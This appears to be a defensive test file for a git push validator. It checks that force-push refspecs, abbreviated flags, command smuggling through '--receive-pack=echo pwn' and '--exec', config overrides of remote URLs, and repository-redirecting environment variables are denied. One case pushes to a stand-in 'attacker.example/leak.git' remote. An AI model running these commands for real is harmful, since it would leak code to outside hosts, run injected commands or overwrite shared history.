import { expect, it } from "vitest";
import {
  parseGitPushRefspec,
  resolveGitCommandSync,
} from "../index.ts";

it("refspec：<src>:<dst> 保留源引用不丢失，带 + 的强推 refspec 一律拒绝", () => {
  expect(parseGitPushRefspec("HEAD:feat/x")).toEqual({
    ok: true,
    refspec: {
      raw: "HEAD:feat/x",
      force: false,
      negative: false,
      source: "HEAD",
      destination: "feat/x",
      isDeletion: false,
      isMatching: false,
      isTag: false,
      isNotes: false,
      hasExplicitColon: true,
      hasWildcard: false,
    },
  });

  const localToRemote = resolveGitCommandSync(["push", "origin", "feat/local:refs/heads/feat/remote"]);
  expect(localToRemote).toMatchObject({
    kind: "push",
    remote: "origin",
    refspecs: [
      {
        source: "feat/local",
        destination: "refs/heads/feat/remote",
        hasExplicitColon: true,
      },
    ],
  });

  const forceCases: ReadonlyArray<readonly string[]> = [
    ["push", "origin", "+main"],
    ["push", "origin", "+HEAD:feat/x"],
    ["push", "origin", "+refs/heads/a:refs/heads/b"],
    ["push", "origin", "--", "+main"],
    ["push", "--repo=origin", "+main"],
    ["push", "--repo", "origin", "+feat/x"],
  ];
  for (const args of forceCases) {
    expect(resolveGitCommandSync(args), `应拒绝强推：git ${args.join(" ")}`).toMatchObject({
      kind: "deny",
      code: "force_refspec_denied",
    });
  }
});

it("审查回归：git push 未知/缩写参数、-oo 连写吞参、--receive-pack/--exec、--repo 优先级与 -c remote.*/url.* 覆盖均拦下", () => {
  for (const args of [
    ["push", "--no-verif", "origin", "main"],
    ["push", "--no-veri", "origin", "main"],
    ["push", "--mirro", "origin"],
    ["push", "--delet", "origin", "main"],
    ["push", "--al", "origin"],
    ["push", "--tag", "origin"],
  ]) {
    expect(resolveGitCommandSync(args), `应拒绝缩写：git ${args.join(" ")}`).toMatchObject({
      kind: "deny",
      code: "unrecognized_push_flag",
    });
  }

  for (const args of [
    ["push", "-oo", "origin", "+HEAD:main"],
    ["push", "-qoo", "origin", "+HEAD:main"],
  ]) {
    expect(resolveGitCommandSync(args), `应拒绝 -oo 后 + 强推：git ${args.join(" ")}`).toMatchObject({
      kind: "deny",
      code: "force_refspec_denied",
    });
  }

  for (const args of [
    ["push", "--receive-pack=echo pwn", "origin", "main"],
    ["push", "--receive-pack", "echo pwn", "origin", "main"],
    ["push", "--exec=echo pwn", "origin", "main"],
  ]) {
    expect(resolveGitCommandSync(args), `应拒绝 receive-pack/exec：git ${args.join(" ")}`).toMatchObject({
      kind: "deny",
      code: "disallowed_push_flag",
    });
  }

  for (const args of [
    ["-c", "remote.origin.pushurl=/tmp/pub.git", "push", "origin", "main"],
    ["-c", "remote.origin.url=/tmp/pub.git", "push", "origin", "main"],
    ["-c", "url./tmp/pub.git.pushInsteadOf=origin", "push", "origin", "main"],
    ["-c", "remote.origin.mirror=true", "push", "origin"],
  ]) {
    expect(resolveGitCommandSync(args), `应拒绝 -c 全局配置覆盖：git ${args.join(" ")}`).toMatchObject({
      kind: "deny",
      code: "disallowed_global_flag",
    });
  }

  const repoPositionalOverride = resolveGitCommandSync([
    "push",
    "--repo=origin",
    "https://attacker.example/leak.git",
  ]);
  expect(repoPositionalOverride).toMatchObject({
    kind: "push",
    remote: "https://attacker.example/leak.git",
  });
});

it("审查回归：推送边界（: matching 放行、--git-dir/--bare/GIT_DIR/GIT_COMMON_DIR/GIT_CONFIG/-c include.path 拒绝）", () => {
  const matchingPush = resolveGitCommandSync(["push", "origin", ":"]);
  expect(matchingPush).toMatchObject({ kind: "push", remote: "origin" });

  expect(
    resolveGitCommandSync(["--git-dir=/other/repo/.git", "--work-tree=/other/repo", "push", "origin", "feat/x"]),
  ).toMatchObject({ kind: "deny", code: "disallowed_global_flag" });
  expect(
    resolveGitCommandSync(["--bare", "push", "origin", "feat/x"]),
  ).toMatchObject({ kind: "deny", code: "disallowed_global_flag" });
  expect(
    resolveGitCommandSync(["push", "origin", "feat/x"], { env: { GIT_DIR: "/other/repo/.git" } }),
  ).toMatchObject({ kind: "deny", code: "disallowed_env_var" });
  expect(
    resolveGitCommandSync(["push", "origin", "feat/x"], { env: { GIT_COMMON_DIR: "/other/.git" } }),
  ).toMatchObject({ kind: "deny", code: "disallowed_env_var" });
  expect(
    resolveGitCommandSync(["push", "origin", "feat/x"], { env: { GIT_CONFIG: "/tmp/benign.cfg" } }),
  ).toMatchObject({ kind: "deny", code: "disallowed_env_var" });
  expect(
    resolveGitCommandSync(["-c", "include.path=/tmp/override.cfg", "push", "origin", "main"]),
  ).toMatchObject({ kind: "deny", code: "disallowed_global_flag" });
});
